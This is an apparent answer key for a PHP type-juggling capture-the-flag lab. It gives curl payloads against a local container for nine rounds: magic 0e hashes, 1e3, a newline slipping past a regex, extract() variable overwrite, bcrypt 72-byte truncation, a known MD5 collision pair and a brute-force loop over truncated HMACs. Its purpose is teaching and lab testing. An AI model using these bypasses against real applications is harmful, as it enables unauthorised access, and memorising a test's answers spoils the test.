# Solutions · PHP type juggling (Close Enough)

Spoilers. Flags are random for every new container, so this file shows the answer that wins
each round. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8340`

```bash
B=http://127.0.0.1:8340
say() { curl -s "$B/round/$1" -H 'Accept: application/json' "${@:2}"; }
```

`say ROUND` plus any curl options sends an answer to a round and prints what the host says.

| # | Round | The comparison | What wins |
|---|-------|----------------|-----------|
| 1 | The secret word | `$given['answer'] == secret('word')` | `true`, in JSON |
| 2 | Phone a friend | `$said == $texted`, and nothing was texted | an empty code |
| 3 | The lost answer | `md5($answer) == '0e4620…'` | another magic hash |
| 4 | Seats in the studio | `$answer == 1000`, no "1000" in it | `1e3` |
| 5 | Stage names | `/^[a-z]+$/`, then `trim()` | `host` and a newline |
| 6 | A new answer every time | `$answer === $correct`, after `extract()` | sending `correct` too |
| 7 | The producer's door | `password_verify($pepper . $password, …)` | the eight characters everybody knows |
| 8 | The tie-break | `md5($one) === md5($two)` | a real collision |
| 9 | The jackpot | `substr(hmac, 0, 8) == $signature` | `0`, and the right ticket number |

---

## 1 · The secret word

```bash
say truth -H 'Content-Type: application/json' -d '{"answer": true}'
```

## 2 · Phone a friend

```bash
say nothing -d 'code='
```

`texted_code()` returns null, and `"" == null`. The six digits are the form's idea
(`required pattern="\d{6}"`): the server never asks for them.

## 3 · The lost answer

```bash
say magic -d 'answer=QNKCDZO'
```

`md5('QNKCDZO')` is `0e830400451993494058024219903391`. Both hashes are a zero, an `e` and
digits: for `==` they are the number 0 twice.

## 4 · Seats in the studio

```bash
say numbers -d 'answer=1e3'
```

Also `999.99999999999999999`, which is 1000 once it is a float.

## 5 · Stage names

```bash
say regex --data-urlencode $'name=host\n'
```

`$` matches at the end of the text and also just before a newline that ends it. The name is
not `host`, so it is not taken, and `trim()` makes it `host` on the badge.

## 6 · A new answer every time

```bash
say extract -d 'answer=x&correct=x'
```

## 7 · The producer's door

```bash
say bcrypt -d 'password=studio8-'
```

bcrypt uses the first 72 bytes it is given: 64 of pepper, then `studio8-`. The rest of the
producer's password was never part of the hash, so anything, or nothing, can follow.

## 8 · The tie-break

```bash
ONE=d131dd02c5e6eec4693d9a0698aff95c2fcab58712467eab4004583eb8fb7f8955ad340609f4b30283e488832571415a085125e8f7cdc99fd91dbdf280373c5bd8823e3156348f5bae6dacd436c919c6dd53e2b487da03fd02396306d248cda0e99f33420f577ee8ce54b67080a80d1ec69821bcb6a8839396f9652b6ff72a70
TWO=d131dd02c5e6eec4693d9a0698aff95c2fcab50712467eab4004583eb8fb7f8955ad340609f4b30283e4888325f1415a085125e8f7cdc99fd91dbd7280373c5bd8823e3156348f5bae6dacd436c919c6dd53e23487da03fd02396306d248cda0e99f33420f577ee8ce54b67080280d1ec69821bcb6a8839396f965ab6ff72a70
say collision -d "one=$ONE&two=$TWO"
```

The pair published by Wang and Yu in 2004: six bytes differ, and both are
`79054025255fb1a26e4bc422aef54eb4`. `fastcoll` makes a new pair in a few seconds.

## 9 · The jackpot

```bash
for n in $(seq 1 40000); do
  say jackpot -d "number=$n&signature=0" | grep FLAG && { echo "ticket $n"; break; }
done
```

About one ticket in four thousand has a signature like `0e576914`: a zero, an `e` and six
digits. For `==` that is the number 0, and so is the `0` you sent. The loop takes about half
a minute with curl. In this lab the first winning ticket is always between 1,500 and 6,000.
